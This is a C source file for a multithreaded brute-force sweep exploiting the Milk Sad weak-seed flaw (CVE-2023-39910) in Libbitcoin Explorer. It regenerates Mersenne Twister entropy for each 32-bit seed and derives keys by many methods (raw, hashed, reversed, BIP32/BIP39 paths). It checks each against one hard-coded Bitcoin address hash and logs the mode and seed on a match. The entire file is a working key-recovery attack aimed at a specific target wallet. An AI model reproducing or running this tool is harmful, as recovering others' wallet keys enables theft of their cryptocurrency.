/* Milk Sad (CVE-2023-39910) bx-seed MT19937 sweep for one BTC target.
 * entropy = bx pseudo_random::fill: per byte draw mt19937 u32, reject v>=256*16777215,
 * byte = v/16777215 (libstdc++ uniform downscale; validated against published milk sad
 * mnemonics for seeds 0,1,500,4294967294,4294967295).
 * modes: 0 raw-key,1 sha256(entropy)-key,2 reversed-key,3 bip32(ent)->84,4 ->44,5 ->49,
 *        6 bip39(ent)->84,7 ->44,8 ->49, 9 combo raw+sha256+reversed.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <time.h>
#include <pthread.h>
#include <stdatomic.h>
#include <unistd.h>
#include <dlfcn.h>
#include <signal.h>
#include <openssl/sha.h>
#include <openssl/ripemd.h>
#include <openssl/hmac.h>
#include <openssl/evp.h>

#define TARGET_HEX "311564348890e005880a9bc834aaa5884f1b5932"
static uint8_t TARGET[20];
static char *WORDS[2048]; static char *WBUFFER=NULL;
static char *g_words_path=(char*)"english.txt";

/* ---------------- MT19937 (std::mt19937 init_genrand) ---------------- */
typedef struct { uint32_t st[624]; int idx; } mt_t;
static void mt_init(mt_t*m,uint32_t seed){
  m->st[0]=seed;
  for(int i=1;i<624;i++) m->st[i]=1812433253u*(m->st[i-1]^(m->st[i-1]>>30))+i;
  m->idx=624;
}
static void mt_twist(mt_t*m){
  for(int i=0;i<624;i++){ uint32_t y=(m->st[i]&0x80000000u)|(m->st[(i+1)%624]&0x7fffffffu);
    m->st[i]=m->st[(i+397)%624]^(y>>1)^((y&1u)?0x9908b0dfu:0u); }
  m->idx=0;
}
static uint32_t mt_next(mt_t*m){
  if(m->idx>=624) mt_twist(m);
  uint32_t y=m->st[m->idx++];
  y^=y>>11; y^=(y<<7)&0x9d2c5680u; y^=(y<<15)&0xefc60000u; y^=y>>18;
  return y;
}
static void bx_entropy(uint32_t seed,uint8_t out[32]){
  mt_t m; mt_init(&m,seed);
  for(int i=0;i<32;i++){ uint32_t v; do{ v=mt_next(&m);}while(v>=256u*16777215u); out[i]=(uint8_t)(v/16777215u); }
}
static void tw_entropy(uint32_t seed,uint8_t *out,int nbytes){
  mt_t m; mt_init(&m,seed);
  for(int i=0;i<nbytes;i++) out[i]=(uint8_t)(mt_next(&m)&0xffu);
}
static void mt64_init(uint64_t st[312],uint64_t seed){
  st[0]=seed; const uint64_t M=6364136223846793005ULL;
  for(int i=1;i<312;i++) st[i]=M*(st[i-1]^(st[i-1]>>62))+(uint64_t)i;
}
static uint64_t mt64_next(uint64_t st[312],int *idx){
  if(*idx>=312){ for(int i=0;i<312;i++){ uint64_t x=(st[i]&0xFFFFFFFF80000000ULL)|(st[(i+1)%312]&0x7FFFFFFFULL);
      st[i]=st[(i+156)%312]^(x>>1)^((x&1)?0xB5026F5AA96619E9ULL:0); } *idx=0; }
  uint64_t y=st[(*idx)++]; y^=(y>>29)&0x5555555555555555ULL; y^=(y<<17)&0x71D67FFFEDA60000ULL;
  y^=(y<<37)&0xFFF7EEE000000000ULL; y^=y>>43; return y;
}
/* ---- variant helpers: (e) bit-reversal, (f) explicit endian MT19937_64 ---- */
static uint8_t brev8(uint8_t b){uint8_t r=0;for(int i=0;i<8;i++){r=(uint8_t)((r<<1)|(b&1));b>>=1;}return r;}
static void brev_each(const uint8_t in[32],uint8_t out[32]){for(int i=0;i<32;i++)out[i]=brev8(in[i]);}
static void bitrev_all(const uint8_t in[32],uint8_t out[32]){
  memset(out,0,32);
  for(int i=0;i<256;i++){int sb=i>>3,sbit=i&7,db=255-i,bb=db>>3,bbit=db&7; if((in[sb]>>sbit)&1) out[bb]|=1<<bbit;}
}
static void mt64_le(uint8_t e[32],uint64_t seed){uint64_t st[312];mt64_init(st,seed);int ix=312;
  for(int i=0;i<4;i++){uint64_t v=mt64_next(st,&ix);for(int b=0;b<8;b++)e[8*i+b]=(uint8_t)(v>>(8*b));}}
static void mt64_be(uint8_t e[32],uint64_t seed){uint64_t st[312];mt64_init(st,seed);int ix=312;
  for(int i=0;i<4;i++){uint64_t v=mt64_next(st,&ix);for(int b=0;b<8;b++)e[8*i+b]=(uint8_t)(v>>(8*(7-b)));}}
static void mt64_rev(uint8_t e[32],uint64_t seed){uint64_t st[312];mt64_init(st,seed);int ix=312;uint64_t w[4];
  for(int i=0;i<4;i++)w[i]=mt64_next(st,&ix);
  for(int i=0;i<4;i++){uint64_t v=w[3-i];memcpy(e+8*i,&v,8);}}

/* ---------------- secp256k1 via coincurve .so ---------------- */
typedef struct{unsigned char data[64];}pubkey_t;
typedef void*(*fn_ctx_create)(unsigned);
typedef int(*fn_pub_create)(const void*,pubkey_t*,const unsigned char*);
typedef size_t(*fn_pub_ser)(const void*,unsigned char*,size_t*,const pubkey_t*,unsigned);
typedef int(*fn_seckey_tweak_add)(const void*,unsigned char*,const unsigned char*);
typedef int(*fn_seckey_verify)(const void*,const unsigned char*);
static fn_ctx_create p_ctx_create; static fn_pub_create p_pub_create; static fn_pub_ser p_pub_ser;
static fn_seckey_tweak_add p_tweak; static fn_seckey_verify p_sk_verify;
static void load_secp(const char*path){
  {const char*lp=getenv("LIBPY"); if(lp&&*lp) dlopen(lp,RTLD_NOW|RTLD_GLOBAL); else dlopen("/usr/local/lib/libpython3.12.so.1.0",RTLD_NOW|RTLD_GLOBAL);}
  void*h=dlopen(path,RTLD_LAZY|RTLD_LOCAL);
  if(!h){fprintf(stderr,"dlopen failed: %s\n",dlerror());exit(9);}
  p_ctx_create=(fn_ctx_create)dlsym(h,"secp256k1_context_create");
  p_pub_create=(fn_pub_create)dlsym(h,"secp256k1_ec_pubkey_create");
  p_pub_ser=(fn_pub_ser)dlsym(h,"secp256k1_ec_pubkey_serialize");
  p_tweak=(fn_seckey_tweak_add)dlsym(h,"secp256k1_ec_seckey_tweak_add");
  p_sk_verify=(fn_seckey_verify)dlsym(h,"secp256k1_ec_seckey_verify");
  if(!p_ctx_create||!p_pub_create||!p_pub_ser||!p_tweak||!p_sk_verify){fprintf(stderr,"dlsym failed\n");exit(9);}
}
#define CTXFLAGS 0x201u
#define EC_COMPRESSED 0x102u

/* ---------------- crypto helpers ---------------- */
static void sha256_buf(const uint8_t*in,size_t n,uint8_t out[32]){ SHA256(in,n,out); }
static void hash160_pub(const uint8_t pub[33],uint8_t out[20]){ uint8_t h[32]; SHA256(pub,33,h); RIPEMD160(h,32,out); }
#define EC_UNCOMPRESSED 0x2u
static int pub_of_uncompressed(void*ctx,const uint8_t k[32],uint8_t pub[65]){
  pubkey_t P; if(!p_pub_create(ctx,&P,k)) return 0; size_t l=65; p_pub_ser(ctx,pub,&l,&P,EC_UNCOMPRESSED); return l==65;
}
static void hash160_bytes(const uint8_t*in,size_t n,uint8_t out[20]){uint8_t h[32];SHA256(in,n,h);RIPEMD160(h,32,out);}
static void hmac512(const uint8_t*key,size_t klen,const uint8_t*data,size_t dlen,uint8_t out[64]){
  unsigned int l=64; HMAC(EVP_sha512(),key,(int)klen,data,dlen,out,&l);
}
static int pub_of(void*ctx,const uint8_t k[32],uint8_t pub[33]){
  pubkey_t P; if(!p_pub_create(ctx,&P,k)) return 0; size_t l=33; p_pub_ser(ctx,pub,&l,&P,EC_COMPRESSED); return l==33;
}
static void be32(uint32_t v,uint8_t out[4]){out[0]=v>>24;out[1]=v>>16;out[2]=v>>8;out[3]=v;}
static int ckd(void*ctx,const uint8_t k[32],const uint8_t c[32],uint32_t idx,uint8_t ok[32],uint8_t oc[32]){
  uint8_t data[37],I[64];
  if(idx & 0x80000000u){ data[0]=0; memcpy(data+1,k,32); }
  else { uint8_t pub[33]; if(!pub_of(ctx,k,pub)) return 0; memcpy(data,pub,33); }
  be32(idx,data+33); hmac512(c,32,data,37,I);
  memcpy(ok,k,32);
  if(!p_tweak(ctx,ok,I)) return 0;
  memcpy(oc,I+32,32); return 1;
}
static int bip32_root(const uint8_t seed[32],uint8_t k[32],uint8_t c[32]){
  uint8_t I[64]; hmac512((const uint8_t*)"Bitcoin seed",12,seed,32,I);
  memcpy(k,I,32); memcpy(c,I+32,32); return 1;
}
static int derive_path(void*ctx,const uint8_t k0[32],const uint8_t c0[32],const uint32_t*path,int n,uint8_t outk[32]){
  uint8_t k[32],c[32],nk[32],nc[32]; memcpy(k,k0,32); memcpy(c,c0,32);
  for(int i=0;i<n;i++){ if(!ckd(ctx,k,c,path[i],nk,nc)) return 0; memcpy(k,nk,32); memcpy(c,nc,32); }
  memcpy(outk,k,32); return 1;
}

/* ---------------- BIP39 ---------------- */
static int load_words(const char*path){
  FILE*f=fopen(path,"rb"); if(!f){perror("english.txt");return 0;}
  fseek(f,0,SEEK_END); long n=ftell(f); fseek(f,0,SEEK_SET);
  WBUFFER=malloc(n+1); if(fread(WBUFFER,1,n,f)!=(size_t)n){fclose(f);return 0;} WBUFFER[n]=0; fclose(f);
  int count=0; char*p=WBUFFER;
  while(p && *p && count<2048){ char*e=strchr(p,'\n'); if(e)*e=0; WORDS[count++]=p; p=e?e+1:NULL; }
  return count==2048;
}
static void mnemonic_from_entropy_n(const uint8_t *ent,int entbytes,char*out,size_t outlen){
  uint8_t cs[32]; SHA256(ent,entbytes,cs);
  int entbits=entbytes*8, csbits=entbits/32, total=entbits+csbits, words=total/11;
  uint8_t data[64]; memset(data,0,sizeof data); memcpy(data,ent,entbytes);
  for(int b=0;b<csbits;b++){ if((cs[0]>>(7-b))&1){ int p=entbits+b; data[p>>3]|=1<<(7-(p&7)); } }
  out[0]=0; size_t pos=0;
  for(int w=0;w<words;w++){
    int bit=w*11; int idx=0;
    for(int b=0;b<11;b++){ int p=bit+b; int byte=p>>3; int sh=7-(p&7); idx=(idx<<1)|((data[byte]>>sh)&1); }
    const char*word=WORDS[idx]; size_t l=strlen(word);
    if(w) out[pos++]=' ';
    memcpy(out+pos,word,l); pos+=l;
  }
  out[pos]=0;
}
static void mnemonic_from_entropy(const uint8_t ent[32],char*out,size_t outlen){ mnemonic_from_entropy_n(ent,32,out,outlen); }
static void bip39_seed64(const char*mnemonic,uint8_t seed[64]){
  PKCS5_PBKDF2_HMAC(mnemonic,(int)strlen(mnemonic),(const unsigned char*)"mnemonic",8,2048,EVP_sha512(),64,seed);
}

/* ---------------- sweep engine ---------------- */
static uint64_t START,END;
static int MODE,NTHREADS;
static atomic_ullong g_next_seed,g_done,g_matched;
static atomic_int g_best;
static double g_t0; static volatile int g_stop,g_term;
static pthread_mutex_t g_mu=PTHREAD_MUTEX_INITIALIZER;
static char g_ckpt[512],g_match[512],g_log[512];
static uint64_t g_ckpt_base;
static int g_total_variants;
static inline int ham20(const uint8_t*a,const uint8_t*b){int d=0;for(int i=0;i<20;i++)d+=__builtin_popcount((unsigned)(a[i]^b[i]));return d;}
static void hexbytes(const uint8_t*b,int n,char*out){for(int i=0;i<n;i++)sprintf(out+2*i,"%02x",b[i]);out[2*n]=0;}
static double nowt(void){struct timespec ts;clock_gettime(CLOCK_MONOTONIC,&ts);return ts.tv_sec+ts.tv_nsec/1e9;}
static void on_term(int s){(void)s;g_term=1;}
static void take_note(const uint8_t h[20],int mode,uint32_t seed){
  int d=ham20(h,TARGET),o;
  while((o=atomic_load(&g_best))>d){ if(atomic_compare_exchange_weak(&g_best,&o,d)) break; }
  if(!memcmp(h,TARGET,20)){
    pthread_mutex_lock(&g_mu);
    FILE*mf=fopen(g_match,"a");
    char hx[41]; hexbytes(h,20,hx);
    if(mf){fprintf(mf,"mode=%d seed=%u hash160=%s\n",mode,seed,hx);fclose(mf);}
    printf("MATCH mode=%d seed=%u hash160=%s\n",mode,seed,hx);fflush(stdout);
    atomic_store(&g_matched,1); g_stop=1;
    pthread_mutex_unlock(&g_mu);
  }
}
static void check_hash(void*ctx,uint8_t k[32],int mode,uint32_t seed){
  uint8_t pub[33],h[20];
  if(!pub_of(ctx,k,pub)) return;
  hash160_pub(pub,h);
  take_note(h,mode,seed);
}
static void handle_seed(void*ctx,uint32_t s,char*mn,int *mnready){
  uint8_t ent[32]; bx_entropy(s,ent);
  uint8_t k[32],c[32],outk[32]; uint32_t p84[5]={84u|0x80000000u,0x80000000u,0x80000000u,0,0};
  uint32_t p44[5]={44u|0x80000000u,0x80000000u,0x80000000u,0,0};
  uint32_t p49[5]={49u|0x80000000u,0x80000000u,0x80000000u,0,0};
  if(MODE==0||MODE==9){ memcpy(k,ent,32); if(p_sk_verify(ctx,k)) check_hash(ctx,k,0,s); }
  if(MODE==1||MODE==9){ uint8_t kk[32]; sha256_buf(ent,32,kk); if(p_sk_verify(ctx,kk)) check_hash(ctx,kk,1,s); }
  if(MODE==2||MODE==9){ uint8_t kk[32]; for(int i=0;i<32;i++)kk[i]=ent[31-i]; if(p_sk_verify(ctx,kk)) check_hash(ctx,kk,2,s); }
  if(MODE==3||MODE==4||MODE==5){
    bip32_root(ent,k,c);
    if(MODE==3 && derive_path(ctx,k,c,p84,5,outk)) check_hash(ctx,outk,3,s);
    if(MODE==4 && derive_path(ctx,k,c,p44,5,outk)) check_hash(ctx,outk,4,s);
    if(MODE==5 && derive_path(ctx,k,c,p49,5,outk)) check_hash(ctx,outk,5,s);
  }
  if(MODE==10||MODE==11||MODE==12){
    uint64_t st[312]; mt64_init(st,(uint64_t)s); int ix=312; uint8_t e[32];
    for(int i=0;i<4;i++){ uint64_t v=mt64_next(st,&ix); memcpy(e+8*i,&v,8); }
    if(MODE==10){ if(p_sk_verify(ctx,e)) check_hash(ctx,e,10,s); }
    if(MODE==11){ uint8_t kk[32]; for(int i=0;i<32;i++)kk[i]=e[31-i]; if(p_sk_verify(ctx,kk)) check_hash(ctx,kk,11,s); }
    if(MODE==12){ uint8_t kk[32]; sha256_buf(e,32,kk); if(p_sk_verify(ctx,kk)) check_hash(ctx,kk,12,s); }
  }
  if(MODE>=19&&MODE<=25){
    if(MODE==19){ uint8_t te[32]; tw_entropy(s,te,32); if(p_sk_verify(ctx,te)) check_hash(ctx,te,19,s); }
    else {
      int nb=(MODE<=22)?16:32; int tag=(nb==16)?116:132;
      uint8_t te[32]; tw_entropy(s,te,nb);
      if(*mnready!=tag){ mnemonic_from_entropy_n(te,nb,mn,512); *mnready=tag; }
      uint8_t sd[64]; bip39_seed64(mn,sd);
      uint8_t I[64]; hmac512((const uint8_t*)"Bitcoin seed",12,sd,64,I);
      uint8_t kk[32],cc[32]; memcpy(kk,I,32); memcpy(cc,I+32,32);
      if((MODE==20||MODE==23) && derive_path(ctx,kk,cc,p84,5,outk)) check_hash(ctx,outk,MODE,s);
      if((MODE==21||MODE==24) && derive_path(ctx,kk,cc,p44,5,outk)) check_hash(ctx,outk,MODE,s);
      if((MODE==22||MODE==25) && derive_path(ctx,kk,cc,p49,5,outk)) check_hash(ctx,outk,MODE,s);
    }
  }
  if(MODE>=13&&MODE<=18){
    int nb=(MODE<=15)?16:24;
    if(*mnready!=nb){ mnemonic_from_entropy_n(ent,nb,mn,512); *mnready=nb; }
    uint8_t sd[64]; bip39_seed64(mn,sd);
    uint8_t I[64]; hmac512((const uint8_t*)"Bitcoin seed",12,sd,64,I);
    memcpy(k,I,32); memcpy(c,I+32,32);
    if(MODE==13 && derive_path(ctx,k,c,p84,5,outk)) check_hash(ctx,outk,13,s);
    if(MODE==14 && derive_path(ctx,k,c,p44,5,outk)) check_hash(ctx,outk,14,s);
    if(MODE==15 && derive_path(ctx,k,c,p49,5,outk)) check_hash(ctx,outk,15,s);
    if(MODE==16 && derive_path(ctx,k,c,p84,5,outk)) check_hash(ctx,outk,16,s);
    if(MODE==17 && derive_path(ctx,k,c,p44,5,outk)) check_hash(ctx,outk,17,s);
    if(MODE==18 && derive_path(ctx,k,c,p49,5,outk)) check_hash(ctx,outk,18,s);
  }
  if(MODE>=6&&MODE<=8){
    if(*mnready!=32){ mnemonic_from_entropy(ent,mn,512); *mnready=32; }
    uint8_t sd[64]; bip39_seed64(mn,sd);
    uint8_t I[64]; hmac512((const uint8_t*)"Bitcoin seed",12,sd,64,I);
    memcpy(k,I,32); memcpy(c,I+32,32);
    if(MODE==6 && derive_path(ctx,k,c,p84,5,outk)) check_hash(ctx,outk,6,s);
    if(MODE==7 && derive_path(ctx,k,c,p44,5,outk)) check_hash(ctx,outk,7,s);
    if(MODE==8 && derive_path(ctx,k,c,p49,5,outk)) check_hash(ctx,outk,8,s);
  }
  if(MODE>=26&&MODE<=31){
    if(MODE==26){ uint8_t be[32]; brev_each(ent,be); if(p_sk_verify(ctx,be)) check_hash(ctx,be,26,s); }
    if(MODE==27){ uint8_t be[32]; bitrev_all(ent,be); if(p_sk_verify(ctx,be)) check_hash(ctx,be,27,s); }
    if(MODE==28){ uint8_t e[32]; mt64_le(e,(uint64_t)s); if(p_sk_verify(ctx,e)) check_hash(ctx,e,28,s); }
    if(MODE==29){ uint8_t e[32]; mt64_be(e,(uint64_t)s); if(p_sk_verify(ctx,e)) check_hash(ctx,e,29,s); }
    if(MODE==30){ uint8_t e[32]; mt64_rev(e,(uint64_t)s); if(p_sk_verify(ctx,e)) check_hash(ctx,e,30,s); }
    if(MODE==31){ uint8_t pub[65],h[20]; if(p_sk_verify(ctx,ent)&&pub_of_uncompressed(ctx,ent,pub)){ hash160_bytes(pub,65,h); take_note(h,31,s);} }
  }
}
static void save_ckpt(uint64_t committed){
  char tmp[600]; snprintf(tmp,sizeof tmp,"%s.tmp",g_ckpt); FILE*f=fopen(tmp,"w");
  if(f){fprintf(f,"committed=%llu\n",(unsigned long long)committed);fclose(f);rename(tmp,g_ckpt);}
}
static void* worker(void*arg){(void)arg;
  void*ctx=p_ctx_create(CTXFLAGS);
  char mn[512]; int mnready=0;
  while(!g_stop&&!g_term){
    uint64_t s=atomic_fetch_add(&g_next_seed,1);
    if(s>=END) break;
    handle_seed(ctx,(uint32_t)s,mn,&mnready);
    atomic_fetch_add(&g_done,1);
  }
  return NULL;
}
static void* monitor(void*arg){(void)arg;
  while(!g_stop){
    struct timespec ts={10,0}; nanosleep(&ts,NULL);
    double el=nowt()-g_t0; uint64_t d=atomic_load(&g_done);
    pthread_mutex_lock(&g_mu);
    printf("PROGRESS mode=%d done=%llu seeds=%llu rate=%.1f/s nearest=%d\n",MODE,(unsigned long long)d,(unsigned long long)d,el>0?d/el:0,atomic_load(&g_best));
    fflush(stdout); save_ckpt(g_ckpt_base+d); pthread_mutex_unlock(&g_mu);
  }
  return NULL;
}
static void self_test(void*ctx){
  uint8_t ent[32],cs[32]; bx_entropy(0,ent); SHA256(ent,32,cs);
  char hx[65]; hexbytes(ent,32,hx);
  char mn[512]; mnemonic_from_entropy(ent,mn,sizeof mn);
  printf("SELFTEST seed0_entropy=%s\nSELFTEST seed0_mnemonic=%s\n",hx,mn);
  printf("SELFTEST seed0_phrase_ok=%d\n", strcmp(mn,"milk sad wage cup reward umbrella raven visa give list decorate bulb gold raise twenty fly manual stand float super gentle climb fold park")==0);
  const char*ab="abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon abandon about";
  uint8_t sd[64]; bip39_seed64(ab,sd);
  uint8_t I[64]; hmac512((const uint8_t*)"Bitcoin seed",12,sd,64,I);
  uint8_t k[32],c[32],outk[32],pub[33],h[20]; memcpy(k,I,32); memcpy(c,I+32,32);
  uint32_t p84[5]={84u|0x80000000u,0x80000000u,0x80000000u,0,0};
  uint32_t p44[5]={44u|0x80000000u,0x80000000u,0x80000000u,0,0};
  if(derive_path(ctx,k,c,p84,5,outk)){ pub_of(ctx,outk,pub); hash160_pub(pub,h); char hh[41]; hexbytes(h,20,hh);
    printf("SELFTEST abandon84_hash160=%s expect=c0cebcd6c3d3ca8c75dc5ec62ebe55330ef910e2 ok=%d\n",hh,!memcmp(h,(uint8_t[]){0xc0,0xce,0xbc,0xd6,0xc3,0xd3,0xca,0x8c,0x75,0xdc,0x5e,0xc6,0x2e,0xbe,0x55,0x33,0x0e,0xf9,0x10,0xe2},20)); }
  if(derive_path(ctx,k,c,p44,5,outk)){ pub_of(ctx,outk,pub); hash160_pub(pub,h); char hh[41]; hexbytes(h,20,hh);
    printf("SELFTEST abandon44_hash160=%s expect=d986ed01b7a22225a70edbf2ba7cfb63a15cb3aa ok=%d\n",hh,!memcmp(h,(uint8_t[]){0xd9,0x86,0xed,0x01,0xb7,0xa2,0x22,0x25,0xa7,0x0e,0xdb,0xf2,0xba,0x7c,0xfb,0x63,0xa1,0x5c,0xb3,0xaa},20)); }
  { uint8_t be[32],h[20],pub[33]; bx_entropy(0,ent); brev_each(ent,be); if(p_sk_verify(ctx,be)&&pub_of(ctx,be,pub)){hash160_pub(pub,h);char hh[41];hexbytes(h,20,hh);
      printf("SELFTEST mode26_seed0_bitrev_hash160=%s match_target=%d\n",hh,!memcmp(h,TARGET,20));} }
  { uint8_t be[32],h[20],pub[33]; bx_entropy(0,ent); bitrev_all(ent,be); if(p_sk_verify(ctx,be)&&pub_of(ctx,be,pub)){hash160_pub(pub,h);char hh[41];hexbytes(h,20,hh);
      printf("SELFTEST mode27_seed0_bitrevall_hash160=%s match_target=%d\n",hh,!memcmp(h,TARGET,20));} }
  { uint8_t e[32],e2[32],h[20],h2v[20],pub[33]; mt64_le(e,0); { uint64_t st[312]; mt64_init(st,0); int ix=312; for(int i=0;i<4;i++){uint64_t v=mt64_next(st,&ix);memcpy(e2+8*i,&v,8);} }
      if(pub_of(ctx,e,pub)){hash160_pub(pub,h);} if(pub_of(ctx,e2,pub)){hash160_pub(pub,h2v);}
      char a[41],b[41]; hexbytes(h,20,a); hexbytes(h2v,20,b);
      printf("SELFTEST mode28_le=%s legacy10=%s le_eq_legacy=%d\n",a,b,!memcmp(h,h2v,20)); }
  { uint8_t e[32],h[20],pub[33]; mt64_be(e,0); if(pub_of(ctx,e,pub)){hash160_pub(pub,h);char hh[41];hexbytes(h,20,hh);printf("SELFTEST mode29_be_seed0_hash160=%s\n",hh);} }
  { uint8_t e[32],h[20],pub[33]; mt64_rev(e,0); if(pub_of(ctx,e,pub)){hash160_pub(pub,h);char hh[41];hexbytes(h,20,hh);printf("SELFTEST mode30_rev_seed0_hash160=%s\n",hh);} }
  { uint8_t k1[32]={0},pub[65],h[20]; k1[31]=1; if(pub_of_uncompressed(ctx,k1,pub)){hash160_bytes(pub,65,h);char hh[41];hexbytes(h,20,hh);
      uint8_t exp[20]={0x91,0xb2,0x4b,0xf9,0xf5,0x28,0x85,0x32,0x96,0x0a,0xc6,0x87,0xab,0xb0,0x35,0x12,0x7b,0x1d,0x28,0xa5};
      printf("SELFTEST mode31_uncompressed_priv1_hash160=%s expect=91b24bf9f5288532960ac687abb035127b1d28a5 ok=%d\n",hh,!memcmp(h,exp,20));} }
  /* wrong-key control */
  uint8_t wk[32]; for(int i=0;i<32;i++) wk[i]=0x11; pub_of(ctx,wk,pub); hash160_pub(pub,h);
  printf("SELFTEST wrongkey_match_target=%d expect=0\n",!memcmp(h,TARGET,20));
}
int main(int argc,char**argv){
  {const char*so=getenv("LIBSECP"); if(!so||!*so) so="/usr/local/lib/python3.12/site-packages/coincurve/_libsecp256k1.cpython-312-x86_64-linux-gnu.so"; load_secp(so);}
  {const char*wp=getenv("WORDS"); if(wp&&*wp) g_words_path=(char*)wp;}
  for(int i=0;i<20;i++){unsigned v;sscanf(TARGET_HEX+2*i,"%2x",&v);TARGET[i]=v;}
  if(!load_words(g_words_path)){fprintf(stderr,"wordlist load failed\n");return 1;}
  if(argc>=2 && !strcmp(argv[1],"selftw")){
    void*ctx=p_ctx_create(CTXFLAGS);
    uint8_t te[32]; tw_entropy(0x8ec170a8u,te,16);
    char mn[512]; mnemonic_from_entropy_n(te,16,mn,sizeof mn);
    printf("SELFTW seed8ec170a8_12w=%s\nSELFTW tw_phrase_ok=%d\n",mn,
      !strcmp(mn,"sorry slush already pass garden decade grid drip machine cradle call put"));
    uint8_t sd[64]; bip39_seed64(mn,sd); uint8_t I[64]; hmac512((const uint8_t*)"Bitcoin seed",12,sd,64,I);
    uint8_t k[32],c[32],outk[32],pub[33],h[20]; memcpy(k,I,32); memcpy(c,I+32,32);
    uint32_t p84[5]={84u|0x80000000u,0x80000000u,0x80000000u,0,0};
    uint32_t p44[5]={44u|0x80000000u,0x80000000u,0x80000000u,0,0};
    if(derive_path(ctx,k,c,p84,5,outk)){ pub_of(ctx,outk,pub); hash160_pub(pub,h); char hh[41]; hexbytes(h,20,hh); printf("SELFTW tw84_hash160=%s\n",hh); }
    if(derive_path(ctx,k,c,p44,5,outk)){ pub_of(ctx,outk,pub); hash160_pub(pub,h); char hh[41]; hexbytes(h,20,hh); printf("SELFTW tw44_hash160=%s\n",hh); }
    return 0;
  }
  if(argc>=2 && !strcmp(argv[1],"selftest")){ void*ctx=p_ctx_create(CTXFLAGS); self_test(ctx); return 0; }
  if(argc<9){fprintf(stderr,"usage: %s <mode> <start> <end> <secs> <threads> <ckpt> <match> <log> [resume]\n",argv[0]);return 1;}
  MODE=atoi(argv[1]); START=strtoull(argv[2],0,10); END=strtoull(argv[3],0,10);
  int secs=atoi(argv[4]); NTHREADS=atoi(argv[5]);
  snprintf(g_ckpt,sizeof g_ckpt,"%s",argv[6]); snprintf(g_match,sizeof g_match,"%s",argv[7]); snprintf(g_log,sizeof g_log,"%s",argv[8]);
  uint64_t resume=START;
  if(argc>=10) resume=strtoull(argv[9],0,10);
  else { FILE*f=fopen(g_ckpt,"r"); if(f){ unsigned long long v=0; if(fscanf(f,"committed=%llu",&v)==1) resume=v; fclose(f);} }
  if(resume<START)resume=START; if(resume>END)resume=END;
  g_ckpt_base=resume;
  atomic_init(&g_next_seed,resume); atomic_init(&g_done,0); atomic_init(&g_matched,0); atomic_init(&g_best,999);
  g_total_variants=(MODE==9)?3:1;
  g_t0=nowt();
  printf("START mode=%d resume=%llu start=%llu end=%llu threads=%d secs=%d target=%s\n",MODE,(unsigned long long)resume,(unsigned long long)START,(unsigned long long)END,NTHREADS,secs,TARGET_HEX);fflush(stdout);
  signal(SIGINT,on_term); signal(SIGTERM,on_term);
  pthread_t mon; pthread_create(&mon,NULL,monitor,NULL);
  pthread_t th[256]; for(int i=0;i<NTHREADS;i++) pthread_create(&th[i],NULL,worker,NULL);
  while(!g_stop&&!g_term){ struct timespec ts={1,0}; nanosleep(&ts,NULL); if(nowt()-g_t0>secs) g_stop=1; if(atomic_load(&g_next_seed)>=END) g_stop=1; }
  g_stop=1; for(int i=0;i<NTHREADS;i++) pthread_join(th[i],NULL); pthread_join(mon,NULL);
  double el=nowt()-g_t0; uint64_t d=atomic_load(&g_done);
  printf("FOOTER mode=%d seeds_scanned=%llu elapsed=%.1fs rate=%.1f/s avg_MHps=%.5f committed=%llu variants=%d nearest=%d matches=%d\n",
     MODE,(unsigned long long)d,el,el>0?d/el:0,el>0?(double)d/el/1e6:0,(unsigned long long)(START+d),g_total_variants,atomic_load(&g_best),atomic_load(&g_matched));
  save_ckpt(g_ckpt_base+d);
  return 0;
}
